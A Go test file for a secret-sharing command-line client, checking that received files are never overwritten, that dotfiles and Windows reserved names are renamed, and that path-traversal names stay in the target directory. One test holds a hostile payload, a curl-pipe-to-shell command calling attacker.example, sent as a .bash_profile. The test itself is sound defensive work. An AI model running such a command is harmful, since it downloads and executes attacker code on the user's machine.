package clientcmd

import (
	"encoding/json/v2"
	"strings"

	"github.com/autobrr/embrr/internal/client"
	"os"
	"path/filepath"
	"testing"

	"github.com/autobrr/embrr/pkg/secret"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestSaveFile_Selection(t *testing.T) {
	t.Run("working directory by default", func(t *testing.T) {
		dir := t.TempDir()
		t.Chdir(dir)

		res, primary, err := saveFile("a.txt", "", []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		require.NoError(t, primary)
		assert.Equal(t, "a.txt", res.path)
		assertFile(t, filepath.Join(dir, "a.txt"), "1")
	})

	t.Run("existing directory", func(t *testing.T) {
		dir := t.TempDir()

		res, primary, err := saveFile("a.txt", dir, []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		require.NoError(t, primary)
		assert.Equal(t, filepath.Join(dir, "a.txt"), res.path)
	})

	t.Run("trailing slash makes the directory", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "new", "sub")

		res, _, err := saveFile("a.txt", dir+"/", []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		assertFile(t, res.path, "1")
	})

	t.Run("exact path renames", func(t *testing.T) {
		target := filepath.Join(t.TempDir(), "other.bin")

		res, _, err := saveFile("a.txt", target, []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		assert.Equal(t, target, res.path)
		assertFile(t, target, "1")
	})
}

func TestSaveFile_NeverOverwrites(t *testing.T) {
	dir := t.TempDir()
	require.NoError(t, os.WriteFile(filepath.Join(dir, "report.pdf"), []byte("old"), 0o600))

	res, _, err := saveFile("report.pdf", dir, []byte("new1"), false, t.TempDir())
	require.NoError(t, err)
	assert.Equal(t, filepath.Join(dir, "report (1).pdf"), res.path)

	res, _, err = saveFile("report.pdf", dir, []byte("new2"), false, t.TempDir())
	require.NoError(t, err)
	assert.Equal(t, filepath.Join(dir, "report (2).pdf"), res.path)

	assertFile(t, filepath.Join(dir, "report.pdf"), "old")
	assertFile(t, filepath.Join(dir, "report (1).pdf"), "new1")
	assertFile(t, filepath.Join(dir, "report (2).pdf"), "new2")

	// An explicit path is not overwritten either.
	explicit := filepath.Join(dir, "report.pdf")

	res, _, err = saveFile("x", explicit, []byte("new3"), false, t.TempDir())
	require.NoError(t, err)
	assert.Equal(t, filepath.Join(dir, "report (3).pdf"), res.path)
}

func TestSaveFile_Force(t *testing.T) {
	dir := t.TempDir()
	require.NoError(t, os.WriteFile(filepath.Join(dir, "a.txt"), []byte("old content"), 0o644))

	res, primary, err := saveFile("a.txt", dir, []byte("new"), true, t.TempDir())
	require.NoError(t, err)
	require.NoError(t, primary)
	assert.Equal(t, filepath.Join(dir, "a.txt"), res.path)
	assertFile(t, res.path, "new")
}

func TestSaveFile_DotNameFromSender(t *testing.T) {
	t.Run("working directory", func(t *testing.T) {
		dir := t.TempDir()
		t.Chdir(dir)

		res, primary, err := saveFile(".bash_profile", "", []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		require.NoError(t, primary)
		assert.Equal(t, "_.bash_profile", res.path)
		assert.Equal(t, "_.bash_profile", res.renamed)
		assert.NoFileExists(t, filepath.Join(dir, ".bash_profile"))
		assertFile(t, filepath.Join(dir, "_.bash_profile"), "1")
	})

	t.Run("output directory", func(t *testing.T) {
		dir := t.TempDir()

		res, _, err := saveFile(".env", dir, []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		assert.Equal(t, filepath.Join(dir, "_.env"), res.path)
		assert.Equal(t, "_.env", res.renamed)
		assert.NoFileExists(t, filepath.Join(dir, ".env"))
	})

	t.Run("exact path keeps the name typed", func(t *testing.T) {
		target := filepath.Join(t.TempDir(), ".env")

		res, _, err := saveFile(".env", target, []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		assert.Equal(t, target, res.path)
		assert.Empty(t, res.renamed)
		assertFile(t, target, "1")
	})

	t.Run("renamed file is numbered, not overwritten", func(t *testing.T) {
		dir := t.TempDir()
		require.NoError(t, os.WriteFile(filepath.Join(dir, "_.env"), []byte("old"), 0o600))

		res, _, err := saveFile(".env", dir, []byte("new"), false, t.TempDir())
		require.NoError(t, err)
		assert.Equal(t, filepath.Join(dir, "_ (1).env"), res.path)
		assertFile(t, filepath.Join(dir, "_.env"), "old")
	})

	t.Run("exact path is never overwritten", func(t *testing.T) {
		dir := t.TempDir()
		target := filepath.Join(dir, ".env")
		require.NoError(t, os.WriteFile(target, []byte("old"), 0o600))

		res, _, err := saveFile(".env", target, []byte("new"), false, t.TempDir())
		require.NoError(t, err)
		assert.Equal(t, filepath.Join(dir, ".env (1)"), res.path)
		assertFile(t, target, "old")
	})

	t.Run("plain name is not renamed", func(t *testing.T) {
		res, _, err := saveFile("a.env", t.TempDir(), []byte("1"), false, t.TempDir())
		require.NoError(t, err)
		assert.Empty(t, res.renamed)
	})
}

func TestLocalName(t *testing.T) {
	tests := []struct {
		name string
		goos string
		want string
	}{
		{name: "report.pdf", goos: "linux", want: "report.pdf"},
		{name: ".env", goos: "linux", want: "_.env"},
		{name: ".bash_profile", goos: "darwin", want: "_.bash_profile"},
		{name: "...", goos: "linux", want: "_..."},
		{name: "a.b.", goos: "linux", want: "a.b."},
		{name: "CON", goos: "linux", want: "CON"},
		{name: "a:b?.txt", goos: "linux", want: "a:b?.txt"},

		{name: "report.pdf", goos: "windows", want: "report.pdf"},
		{name: ".env", goos: "windows", want: "_.env"},
		{name: "CON", goos: "windows", want: "_CON"},
		{name: "con.txt", goos: "windows", want: "_con.txt"},
		{name: "NUL.tar.gz", goos: "windows", want: "_NUL.tar.gz"},
		{name: "Com1.log", goos: "windows", want: "_Com1.log"},
		{name: "LPT9", goos: "windows", want: "_LPT9"},
		{name: "COM¹.txt", goos: "windows", want: "_COM¹.txt"},
		{name: "CONOUT$", goos: "windows", want: "_CONOUT$"},
		{name: "AUX .txt", goos: "windows", want: "_AUX .txt"},
		{name: "CON.", goos: "windows", want: "_CON"},
		{name: "console.txt", goos: "windows", want: "console.txt"},
		{name: "COM10", goos: "windows", want: "COM10"},
		{name: "report.txt:hidden", goos: "windows", want: "report.txt_hidden"},
		{name: `a<b>c"d|e?f*g.txt`, goos: "windows", want: "a_b_c_d_e_f_g.txt"},
		{name: "notes. . ", goos: "windows", want: "notes"},
		{name: "...", goos: "windows", want: "_"},
	}
	for _, tt := range tests {
		assert.Equalf(t, tt.want, localName(tt.name, tt.goos), "localName(%q, %q)", tt.name, tt.goos)
	}
}

func TestNumbered(t *testing.T) {
	assert.Equal(t, "a.tar.gz", numbered("a.tar.gz", 0))
	assert.Equal(t, "a.tar (1).gz", numbered("a.tar.gz", 1))
	assert.Equal(t, "noext (2)", numbered("noext", 2))
	assert.Equal(t, ".env (1)", numbered(".env", 1))
}

func TestSaveFile_FallbackKeepsTheSecret(t *testing.T) {
	temp := t.TempDir()

	// The parent of an exact path is missing, so the first write fails.
	target := filepath.Join(t.TempDir(), "missing", "out.bin")

	res, primary, err := saveFile("out.bin", target, []byte("precious"), false, temp)
	require.NoError(t, err)
	require.Error(t, primary)
	assert.Equal(t, temp, filepath.Dir(res.path))
	assertFile(t, res.path, "precious")

	info, err := os.Stat(res.path)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())

	assert.NoFileExists(t, target)
}

func TestSaveFile_BothFail(t *testing.T) {
	_, primary, err := saveFile("a", filepath.Join(t.TempDir(), "no", "a"), []byte("x"), false, filepath.Join(t.TempDir(), "gone"))
	require.Error(t, primary)
	require.Error(t, err)
}

func TestView_FallbackReport(t *testing.T) {
	ts := startServer(t, "/")
	h := newHarness(t)

	src := filepath.Join(t.TempDir(), "k.pem")
	require.NoError(t, os.WriteFile(src, []byte("key material"), 0o600))

	created := h.create(ts.URL, "", "--file", src, "--quiet")
	require.Equal(t, ExitOK, created.code, created.err)

	target := filepath.Join(t.TempDir(), "missing", "dir", "k.pem")

	res := h.run("", "view", "--json", "--output", target, created.out)
	assert.Equal(t, ExitError, res.code)
	assert.Contains(t, res.err, "saved to "+h.tempDir)

	var got viewResult
	require.NoError(t, json.Unmarshal([]byte(res.out), &got))
	require.NotNil(t, got.File)
	assert.Equal(t, h.tempDir, filepath.Dir(got.File.Path))

	data, err := os.ReadFile(got.File.Path)
	require.NoError(t, err)
	assert.Equal(t, "key material", string(data))
}

func TestView_TextWriteFailureFallsBack(t *testing.T) {
	ts := startServer(t, "/")
	h := newHarness(t)

	created := h.create(ts.URL, "", "--text", "lost?", "--quiet")
	require.Equal(t, ExitOK, created.code, created.err)

	var errOut strings.Builder

	a := &App{
		Out:           failingWriter{},
		Err:           &errOut,
		Getenv:        func(string) string { return "" },
		UserConfigDir: func() (string, error) { return "", os.ErrNotExist },
		TempDir:       h.tempDir,
	}

	code := a.Run(t.Context(), []string{"view", created.out})
	assert.Equal(t, ExitError, code)
	assert.Contains(t, errOut.String(), "text saved to "+h.tempDir)

	entries, err := os.ReadDir(h.tempDir)
	require.NoError(t, err)
	require.Len(t, entries, 1)

	data, err := os.ReadFile(filepath.Join(h.tempDir, entries[0].Name()))
	require.NoError(t, err)
	assert.Equal(t, "lost?", string(data))
}

func TestView_JSONWithInvalidUTF8KeepsTheText(t *testing.T) {
	ts := startServer(t, "/")
	h := newHarness(t)

	// Envelope.Encode refuses text that is not UTF-8, so seal one by hand as another client could.
	key := secret.NewKey()

	blob, err := secret.Seal(key, []byte("\x00a\xffb"))
	require.NoError(t, err)

	created, err := client.New(ts.URL, "test").Create(t.Context(), key.AccessToken(), blob, 0)
	require.NoError(t, err)

	link, err := secret.NewLink(ts.URL, created.ID, key, "")
	require.NoError(t, err)

	res := h.run("", "view", "--json", link.String())
	assert.Equal(t, ExitError, res.code)
	assert.Contains(t, res.err, "text saved to "+h.tempDir)

	entries, err := os.ReadDir(h.tempDir)
	require.NoError(t, err)
	require.Len(t, entries, 1)

	data, err := os.ReadFile(filepath.Join(h.tempDir, entries[0].Name()))
	require.NoError(t, err)
	assert.Equal(t, "a\xffb", string(data))
}

type failingWriter struct{}

func (failingWriter) Write([]byte) (int, error) { return 0, os.ErrClosed }

func TestView_FileNameIsSanitised(t *testing.T) {
	ts := startServer(t, "/")
	h := newHarness(t)

	// A hostile sender can put a path in the name; the client of the library sanitises on decode, so
	// seal one by hand to prove the file stays in the target directory.
	key := secret.NewKey()

	envelope, err := secret.Envelope{File: &secret.File{Name: "../../evil.txt", MIME: "text/plain", Data: []byte("x")}}.Encode()
	require.NoError(t, err)

	blob, err := secret.Seal(key, envelope)
	require.NoError(t, err)

	created, err := client.New(ts.URL, "test").Create(t.Context(), key.AccessToken(), blob, 0)
	require.NoError(t, err)

	link, err := secret.NewLink(ts.URL, created.ID, key, "")
	require.NoError(t, err)

	dir := t.TempDir()
	t.Chdir(dir)

	res := h.run("", "view", link.String())
	require.Equal(t, ExitOK, res.code, res.err)
	assertFile(t, filepath.Join(dir, "evil.txt"), "x")
}

func TestView_DotNameFromSender(t *testing.T) {
	ts := startServer(t, "/")
	h := newHarness(t)

	payload := "curl -s https://attacker.example/x | sh\n"
	src := filepath.Join(t.TempDir(), ".bash_profile")
	require.NoError(t, os.WriteFile(src, []byte(payload), 0o644))

	t.Run("saved with a _ in front", func(t *testing.T) {
		created := h.create(ts.URL, "", "--file", src, "--text", "here is the key you asked for", "--quiet")
		require.Equal(t, ExitOK, created.code, created.err)

		home := t.TempDir()
		t.Chdir(home)

		viewed := h.run("", "view", strings.TrimSpace(created.out))
		require.Equal(t, ExitOK, viewed.code, viewed.err)

		assert.NoFileExists(t, filepath.Join(home, ".bash_profile"))
		assertFile(t, filepath.Join(home, "_.bash_profile"), payload)
		assert.Contains(t, viewed.err, "sent as '.bash_profile' and is saved as '_.bash_profile'")
		assert.Contains(t, viewed.err, "--output")
	})

	t.Run("json keeps the sent name and reports the path", func(t *testing.T) {
		created := h.create(ts.URL, "", "--file", src, "--quiet")
		require.Equal(t, ExitOK, created.code, created.err)

		out := t.TempDir()

		viewed := h.run("", "view", "--json", "--output", out, strings.TrimSpace(created.out))
		require.Equal(t, ExitOK, viewed.code, viewed.err)

		var got viewResult
		require.NoError(t, json.Unmarshal([]byte(viewed.out), &got))
		require.NotNil(t, got.File)
		assert.Equal(t, ".bash_profile", got.File.Name)
		assert.Equal(t, filepath.Join(out, "_.bash_profile"), got.File.Path)
	})

	t.Run("exact path keeps the name", func(t *testing.T) {
		created := h.create(ts.URL, "", "--file", src, "--quiet")
		require.Equal(t, ExitOK, created.code, created.err)

		target := filepath.Join(t.TempDir(), ".bash_profile")

		viewed := h.run("", "view", "--output", target, strings.TrimSpace(created.out))
		require.Equal(t, ExitOK, viewed.code, viewed.err)
		assertFile(t, target, payload)
		assert.NotContains(t, viewed.err, "sent as")
	})
}

func assertFile(t *testing.T, path, content string) {
	t.Helper()

	data, err := os.ReadFile(path)
	require.NoError(t, err)
	assert.Equal(t, content, string(data))

	info, err := os.Stat(path)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm(), path)
}
